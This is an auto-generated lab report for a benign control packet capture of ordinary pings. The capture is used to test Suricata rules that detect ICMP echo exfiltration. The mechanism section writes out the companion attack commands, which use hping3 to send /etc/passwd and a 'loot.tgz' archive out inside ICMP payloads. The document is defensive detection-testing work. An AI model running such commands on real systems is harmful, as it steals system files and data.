# benign.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T21:06:46Z; regenerate with: cyberlab doc <lab> benign.pcap -->

See mechanism.md.

| | |
|---|---|
| Mission | hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings, for a blind Suricata 7 rule test (issue #91 batch 2, writer suricata-G2) |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `g2suri-icmp-exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:44:49Z |
| Frames | 42 (ether, pcap) |
| Duration | 8.079270 seconds (first packet 2026-12-05 20:44:27.062321 UTC) |
| Size | 16916 bytes |
| SHA-256 | `4e4fb8b40548bde42b323f74fce12415674e9d1ce6db4bc00b41c273cb417e35` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Client `172.28.0.2`** (lab service `generator`, `g2suri/tools:1`) talks to **Server `172.28.0.1`** (lab service `victim`, `g2suri/tools:1`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Client<br/>172.28.0.2<br/>service generator<br/>g2suri/tools:1"]
    n1["Server<br/>172.28.0.1<br/>service victim<br/>g2suri/tools:1"]
  end
  n0 -- "21 frames" --> n1
  n1 -- "21 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Client | `172.28.0.2` | `ba:62:3c:84:79:83` | `generator` (`g2suri/tools:1`) | 21 | 21 | Docker, while the lab ran |
| Server | `172.28.0.1` | `7a:eb:85:26:46:15` | `victim` (`g2suri/tools:1`) | 21 | 21 | Docker, while the lab ran |

_The lab's `generator` service is the client and its `victim` service the server: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** tool source and documentation fetched in this run → attack-text.pcap: hping3 -1 -E /etc/passwd -d 100 -c 15; attack-binary.pcap: hping3 -1 -E loot.tgz -d 1000 -c 15

## What it contains

- **Protocol:** see docker-compose capture filter (icmp)
- **Made for:** suricata-rule-generator (unattended, writer suricata-G2) replays the traces in Suricata 7.0.17
- **Mission scope:** hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings; traces for suricata-rule-generator test_rule.sh
- **Requested:** 2026-12-05: initial traces (attack-text.pcap, attack-binary.pcap, benign.pcap)

### Exchange

30 of 42 frames, in order, from `tshark -n`: dashed arrows are sent by the server, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Client<br/>172.28.0.2
  participant p1 as Server<br/>172.28.0.1
  p0->>p1: [1] 0.000 s ICMP Echo (ping) request  id=0x0001, seq=1/256, ttl=64
  p1-->>p0: [2] 0.000 s ICMP Echo (ping) reply    id=0x0001, seq=1/256, ttl=64 (r…
  p0->>p1: [3] 0.206 s ICMP Echo (ping) request  id=0x0001, seq=2/512, ttl=64
  p1-->>p0: [4] 0.206 s ICMP Echo (ping) reply    id=0x0001, seq=2/512, ttl=64 (r…
  p0->>p1: [5] 0.415 s ICMP Echo (ping) request  id=0x0001, seq=3/768, ttl=64
  p1-->>p0: [6] 0.415 s ICMP Echo (ping) reply    id=0x0001, seq=3/768, ttl=64 (r…
  p0->>p1: [7] 0.622 s ICMP Echo (ping) request  id=0x0001, seq=4/1024, ttl=64
  p1-->>p0: [8] 0.622 s ICMP Echo (ping) reply    id=0x0001, seq=4/1024, ttl=64 (…
  p0->>p1: [9] 0.831 s ICMP Echo (ping) request  id=0x0001, seq=5/1280, ttl=64
  p1-->>p0: [10] 0.831 s ICMP Echo (ping) reply    id=0x0001, seq=5/1280, ttl=64 …
  p0->>p1: [11] 0.832 s ICMP Echo (ping) request  id=0x0002, seq=1/256, ttl=64
  p1-->>p0: [12] 0.832 s ICMP Echo (ping) reply    id=0x0002, seq=1/256, ttl=64 (…
  p0->>p1: [13] 1.038 s ICMP Echo (ping) request  id=0x0002, seq=2/512, ttl=64
  p1-->>p0: [14] 1.038 s ICMP Echo (ping) reply    id=0x0002, seq=2/512, ttl=64 (…
  p0->>p1: [15] 1.246 s ICMP Echo (ping) request  id=0x0002, seq=3/768, ttl=64
  p1-->>p0: [16] 1.246 s ICMP Echo (ping) reply    id=0x0002, seq=3/768, ttl=64 (…
  p0->>p1: [17] 1.454 s ICMP Echo (ping) request  id=0x0002, seq=4/1024, ttl=64
  p1-->>p0: [18] 1.454 s ICMP Echo (ping) reply    id=0x0002, seq=4/1024, ttl=64 …
  p0->>p1: [19] 1.663 s ICMP Echo (ping) request  id=0x0002, seq=5/1280, ttl=64
  p1-->>p0: [20] 1.663 s ICMP Echo (ping) reply    id=0x0002, seq=5/1280, ttl=64 …
  p0->>p1: [21] 1.665 s ICMP Echo (ping) request  id=0x000d, seq=0/0, ttl=64
  p1-->>p0: [22] 1.665 s ICMP Echo (ping) reply    id=0x000d, seq=0/0, ttl=64 (re…
  p0->>p1: [23] 2.665 s ICMP Echo (ping) request  id=0x000d, seq=1/256, ttl=64
  p1-->>p0: [24] 2.665 s ICMP Echo (ping) reply    id=0x000d, seq=1/256, ttl=64 (…
  p0->>p1: [25] 3.665 s ICMP Echo (ping) request  id=0x000d, seq=2/512, ttl=64
  p1-->>p0: [26] 3.665 s ICMP Echo (ping) reply    id=0x000d, seq=2/512, ttl=64 (…
  p0->>p1: [27] 4.665 s ICMP Echo (ping) request  id=0x000d, seq=3/768, ttl=64
  p1-->>p0: [28] 4.665 s ICMP Echo (ping) reply    id=0x000d, seq=3/768, ttl=64 (…
  p0->>p1: [29] 5.665 s ICMP Echo (ping) request  id=0x000d, seq=4/1024, ttl=64
  p1-->>p0: [30] 5.665 s ICMP Echo (ping) reply    id=0x000d, seq=4/1024, ttl=64 …
  Note over p0,p1: 12 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.5 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.5", "1", "1.5", "2", "2.5", "3", "3.5", "4", "4.5", "5", "5.5", "6", "6.5", "7", "7.5", "8"]
  y-axis "frames"
  bar [6, 6, 6, 4, 0, 2, 0, 2, 0, 2, 0, 4, 0, 2, 0, 6, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "ICMP" : 42
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:42 bytes:16220
  ip                                     frames:42 bytes:16220
    icmp                                 frames:42 bytes:16220
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                21 8110 bytes      21 8110 bytes      42 16 kB         0.000000000         8.0793
```

Packets (first 40 of 42) (`tshark -n -r benign.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0001, seq=1/256, ttl=64
    2   0.000021   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0001, seq=1/256, ttl=64 (request in 1)
    3   0.206346   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0001, seq=2/512, ttl=64
    4   0.206363   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0001, seq=2/512, ttl=64 (request in 3)
    5   0.415266   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0001, seq=3/768, ttl=64
    6   0.415283   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0001, seq=3/768, ttl=64 (request in 5)
    7   0.622340   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0001, seq=4/1024, ttl=64
    8   0.622357   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0001, seq=4/1024, ttl=64 (request in 7)
    9   0.831250   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0001, seq=5/1280, ttl=64
   10   0.831267   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0001, seq=5/1280, ttl=64 (request in 9)
   11   0.832278   172.28.0.2 → 172.28.0.1   ICMP 1042 Echo (ping) request  id=0x0002, seq=1/256, ttl=64
   12   0.832288   172.28.0.1 → 172.28.0.2   ICMP 1042 Echo (ping) reply    id=0x0002, seq=1/256, ttl=64 (request in 11)
   13   1.038351   172.28.0.2 → 172.28.0.1   ICMP 1042 Echo (ping) request  id=0x0002, seq=2/512, ttl=64
   14   1.038370   172.28.0.1 → 172.28.0.2   ICMP 1042 Echo (ping) reply    id=0x0002, seq=2/512, ttl=64 (request in 13)
   15   1.246245   172.28.0.2 → 172.28.0.1   ICMP 1042 Echo (ping) request  id=0x0002, seq=3/768, ttl=64
   16   1.246259   172.28.0.1 → 172.28.0.2   ICMP 1042 Echo (ping) reply    id=0x0002, seq=3/768, ttl=64 (request in 15)
   17   1.454256   172.28.0.2 → 172.28.0.1   ICMP 1042 Echo (ping) request  id=0x0002, seq=4/1024, ttl=64
   18   1.454272   172.28.0.1 → 172.28.0.2   ICMP 1042 Echo (ping) reply    id=0x0002, seq=4/1024, ttl=64 (request in 17)
   19   1.663256   172.28.0.2 → 172.28.0.1   ICMP 1042 Echo (ping) request  id=0x0002, seq=5/1280, ttl=64
   20   1.663274   172.28.0.1 → 172.28.0.2   ICMP 1042 Echo (ping) reply    id=0x0002, seq=5/1280, ttl=64 (request in 19)
   21   1.664621   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x000d, seq=0/0, ttl=64
   22   1.664633   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x000d, seq=0/0, ttl=64 (request in 21)
   23   2.664681   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x000d, seq=1/256, ttl=64
   24   2.664697   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x000d, seq=1/256, ttl=64 (request in 23)
   25   3.664751   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x000d, seq=2/512, ttl=64
   26   3.664767   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x000d, seq=2/512, ttl=64 (request in 25)
   27   4.664818   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x000d, seq=3/768, ttl=64
   28   4.664836   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x000d, seq=3/768, ttl=64 (request in 27)
   29   5.664992   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x000d, seq=4/1024, ttl=64
   30   5.665010   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x000d, seq=4/1024, ttl=64 (request in 29)
   31   5.666034   172.28.0.2 → 172.28.0.1   ICMP 542 Echo (ping) request  id=0x000e, seq=0/0, ttl=64
   32   5.666043   172.28.0.1 → 172.28.0.2   ICMP 542 Echo (ping) reply    id=0x000e, seq=0/0, ttl=64 (request in 31)
   33   6.666088   172.28.0.2 → 172.28.0.1   ICMP 542 Echo (ping) request  id=0x000e, seq=1/256, ttl=64
   34   6.666103   172.28.0.1 → 172.28.0.2   ICMP 542 Echo (ping) reply    id=0x000e, seq=1/256, ttl=64 (request in 33)
   35   7.666159   172.28.0.2 → 172.28.0.1   ICMP 542 Echo (ping) request  id=0x000e, seq=2/512, ttl=64
   36   7.666176   172.28.0.1 → 172.28.0.2   ICMP 542 Echo (ping) reply    id=0x000e, seq=2/512, ttl=64 (request in 35)
   37   7.667385   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0003, seq=1/256, ttl=64
   38   7.667405   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0003, seq=1/256, ttl=64 (request in 37)
   39   7.871242   172.28.0.2 → 172.28.0.1   ICMP 98 Echo (ping) request  id=0x0003, seq=2/512, ttl=64
   40   7.871260   172.28.0.1 → 172.28.0.2   ICMP 98 Echo (ping) reply    id=0x0003, seq=2/512, ttl=64 (request in 39)
… 2 more
```

</details>

## Mechanism: hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings

**Who is who:** the attacker (or client) is the lab's `generator` service; the victim (or server) is the `victim` service. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-text.pcap, hping3 -1 -E /etc/passwd -d 100 -c 15, attack-binary.pcap, hping3 -1 -E loot.tgz -d 1000 -c 15
  V-->>G: server replies
```

Attack traces: attack-text.pcap: hping3 -1 -E /etc/passwd -d 100 -c 15; attack-binary.pcap: hping3 -1 -E loot.tgz -d 1000 -c 15.
Benign traces: benign.pcap: iputils ping (56 and 1000 bytes, -p ff) and busybox ping (56, 500 bytes).
What a detector keys on: see the rule header comments in rules-suricata/ (Signal line).

### In this trace

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: benign traffic
```

Real lab capture of mode benign; must stay silent (look-alike traces are reported only).

### References

- [MITRE ATT&CK](https://attack.mitre.org/) — T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "icmp.type == 8", "min": 20},
  {"filter": "icmp.type == 0", "min": 20, "claim": "replies"}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 42 frames (1..10000)
- PASS 'icmp.type == 8' matches 21 frame(s), expected 20..∞
- PASS 'icmp.type == 0' matches 21 frame(s), expected 20..∞ [claim: replies]

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode benign"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/benign.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 4 checks, PASS"]
  s6["out/benign.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in the lab image g2suri/tools:1 (Ubuntu 24.04 packages, pinned-source builds of dnscat2/dnschef/DHCPig)
- **Server/client:** g2suri/tools:1 (images/tools/Dockerfile in the writer work dir)
- **Command:** `cyberlab run <lab> benign`
- **Environment:** `MODE=benign`, `PCAP=benign`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/benign.pcap icmp` (network of `service:victim`) |
| generator | `g2suri/tools:1` | `bash /lab/gen.sh benign` |
| victim | `g2suri/tools:1` | `bash /lab/victim.sh benign` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `g2suri/tools:1` | `sha256:7965b7b966f0` | — | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `9625ed11ee2a0751…` | same |
| [`gen.sh`](../gen.sh) | `8710b9e651046dc2…` | same |
| [`run-attack-binary.log`](../run-attack-binary.log) | `596cd8b5bfb1ecd8…` | **missing** |
| [`run-attack-text.log`](../run-attack-text.log) | `d4ca949a0167aa81…` | **missing** |
| [`run-benign.log`](../run-benign.log) | `b57d7c41620b7788…` | **missing** |
| [`victim.sh`](../victim.sh) | `4fdb13154da1b630…` | same |

> Some inputs changed after this trace was generated (a later request edited the lab). Restore the recorded versions before reproducing it byte for byte, or expect the differences those edits make.

Generator output (last 15 lines of [`benign.generator.log`](benign.generator.log)):

```text
508 bytes from 172.28.0.1: seq=1 ttl=64 time=0.054 ms
508 bytes from 172.28.0.1: seq=2 ttl=64 time=0.059 ms

--- 172.28.0.1 ping statistics ---
3 packets transmitted, 3 packets received, 0% packet loss
round-trip min/avg/max = 0.028/0.047/0.059 ms
PATTERN: 0xff
PING 172.28.0.1 (172.28.0.1) 56(84) bytes of data.
64 bytes from 172.28.0.1: icmp_seq=1 ttl=64 time=0.046 ms
64 bytes from 172.28.0.1: icmp_seq=2 ttl=64 time=0.040 ms
64 bytes from 172.28.0.1: icmp_seq=3 ttl=64 time=0.039 ms

--- 172.28.0.1 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 412ms
rtt min/avg/max/mdev = 0.039/0.041/0.046/0.003 ms
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`g2suri-icmp-exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> benign` with the copy as `<lab-dir>`. It regenerates `out/benign.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
